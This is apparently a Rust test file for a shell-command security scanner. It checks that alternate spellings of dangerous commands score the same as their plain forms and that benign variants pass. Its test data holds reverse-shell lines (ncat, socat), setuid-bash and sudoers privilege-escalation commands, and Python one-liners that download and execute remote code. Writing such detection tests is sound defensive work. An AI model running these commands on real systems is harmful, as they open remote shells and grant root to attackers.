//! More spellings of the dangerous commands: each is judged as its plain form is.

use scanner::config::Config;
use scanner::modules::common::analyze_command;
use scanner::Severity;

fn worst(line: &str) -> Option<Severity> {
    analyze_command(line, &Config::default()).iter().map(|i| i.severity).max()
}

#[test]
fn other_spellings_are_judged_as_the_plain_command() {
    let cases: [(&str, &str); 31] = [
        ("ncat -e /bin/sh 203.0.113.9 443", "ncat --exec=/bin/sh 203.0.113.9 443"),
        ("ncat -e /bin/sh 203.0.113.9 443", "ncat --sh-exec='bash -i' 203.0.113.9 443"),
        ("ncat -e /bin/sh 203.0.113.9 443", "nc 203.0.113.9 443 -e/bin/sh"),
        ("socat TCP:203.0.113.9:443 EXEC:/bin/sh", "socat TCP:203.0.113.9:443 SHELL:/bin/sh"),
        ("install -m 4755 /bin/bash /opt/b", "install -Dm4755 /bin/bash /opt/b"),
        ("install -m 4755 /bin/bash /opt/b", "install -o root -Dm 4755 /bin/bash /opt/b"),
        ("usermod -aG sudo anna", "usermod -g sudo anna"),
        ("usermod -aG sudo anna", "useradd -g sudo anna"),
        ("usermod -aG sudo anna", "gpasswd -M anna,root sudo"),
        ("usermod -aG sudo anna", "groupmems -a anna -g sudo"),
        ("usermod -aG sudo anna", "adduser --ingroup sudo anna"),
        ("usermod -aG sudo anna", "adduser --ingroup=sudo anna"),
        ("cp x /etc/sudoers.d/", "cp -t /etc/sudoers.d x"),
        ("cp x /etc/sudoers.d/", "cp --target-directory=/etc/sudoers.d x"),
        ("cp x /etc/sudoers.d/", "install -t /etc/sudoers.d x"),
        ("cp x /etc/sudoers.d/", "install -Dt /etc/sudoers.d x"),
        ("sed -i 's/a/b/' /etc/sudoers", "sed -Ei 's/a/b/' /etc/sudoers"),
        ("sed -i 's/a/b/' /etc/sudoers", "sed -ri 's/a/b/' /etc/sudoers"),
        ("sed -i 's/a/b/' /etc/sudoers", "sed -i --expression='s/a/b/' /etc/sudoers"),
        ("sed -i 's/a/b/' /etc/sudoers", "sed -i -e 's/a/b/' /etc/sudoers"),
        (
            "echo 'anna ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers",
            "echo 'anna ALL=(ALL) NOPASSWD:ALL' | EDITOR='tee -a' visudo",
        ),
        ("/tmp/x", "cd /tmp && ./x"),
        ("/dev/shm/x", "cd /dev/shm; ./x"),
        ("node -e \"require('child_process').exec('id')\"", "nodejs -e \"require('child_process').exec('id')\""),
        ("/tmp/.x", "cd /tmp/ && ./.x"),
        // 0.40.69: `function f { … }`, a script given to a shell, and `pushd`
        ("usermod -aG sudo anna", "function f { usermod -aG sudo anna; }"),
        ("usermod -aG sudo anna", "f() { usermod -aG sudo anna; }"),
        ("/tmp/x", "cd /tmp && bash x.sh"),
        ("/tmp/x", "pushd /tmp; ./a"),
        ("/tmp/x", "cd /tmp; sh ./x.sh"),
        ("/dev/shm/x", "pushd /dev/shm && python3 -u a.py"),
    ];
    for (plain, other) in cases {
        assert!(worst(plain).is_some(), "{plain}");
        assert_eq!(worst(other), worst(plain), "{other}: {:?}", analyze_command(other, &Config::default()));
    }
}

#[test]
fn python_that_downloads_code_and_runs_it_is_critical() {
    for line in [
        "python3 -c \"import urllib.request;exec(urllib.request.urlopen('http://203.0.113.9/a').read())\"",
        "python3 -c \"import requests;exec(requests.get('http://203.0.113.9/a').text)\"",
    ] {
        assert_eq!(worst(line), Some(Severity::Critical), "{line}");
    }
}

#[test]
fn the_ordinary_forms_stay_quiet() {
    for line in [
        "sed -n 's/a/b/p' /etc/sudoers",
        "sed -e 's/a/b/' /etc/sudoers",
        "cp -t /srv/backup /etc/hosts",
        "usermod -g users anna",
        "groupmems -l -g sudo",
        "adduser --ingroup users anna",
        "visudo -c",
        "EDITOR=vim visudo",
        "cd /srv && ./configure",
        "cd /srv && bash build.sh",
        "pushd /srv; ./configure",
        "cd /tmp && bash -c 'echo hi'",
        "cd /tmp && python3 -m http.server",
        "function greet { echo hi; }",
        "nc -z 203.0.113.9 443",
        "python3 -c 'import urllib.parse; print(1)'",
    ] {
        assert!(worst(line) < Some(Severity::High), "{line}: {:?}", analyze_command(line, &Config::default()));
    }
}

#[test]
fn incus_groups_are_nearly_root() {
    for line in ["usermod -aG incus-admin anna", "gpasswd -a anna incus", "adduser anna incus-admin"] {
        assert_eq!(worst(line), Some(Severity::High), "{line}");
    }
}
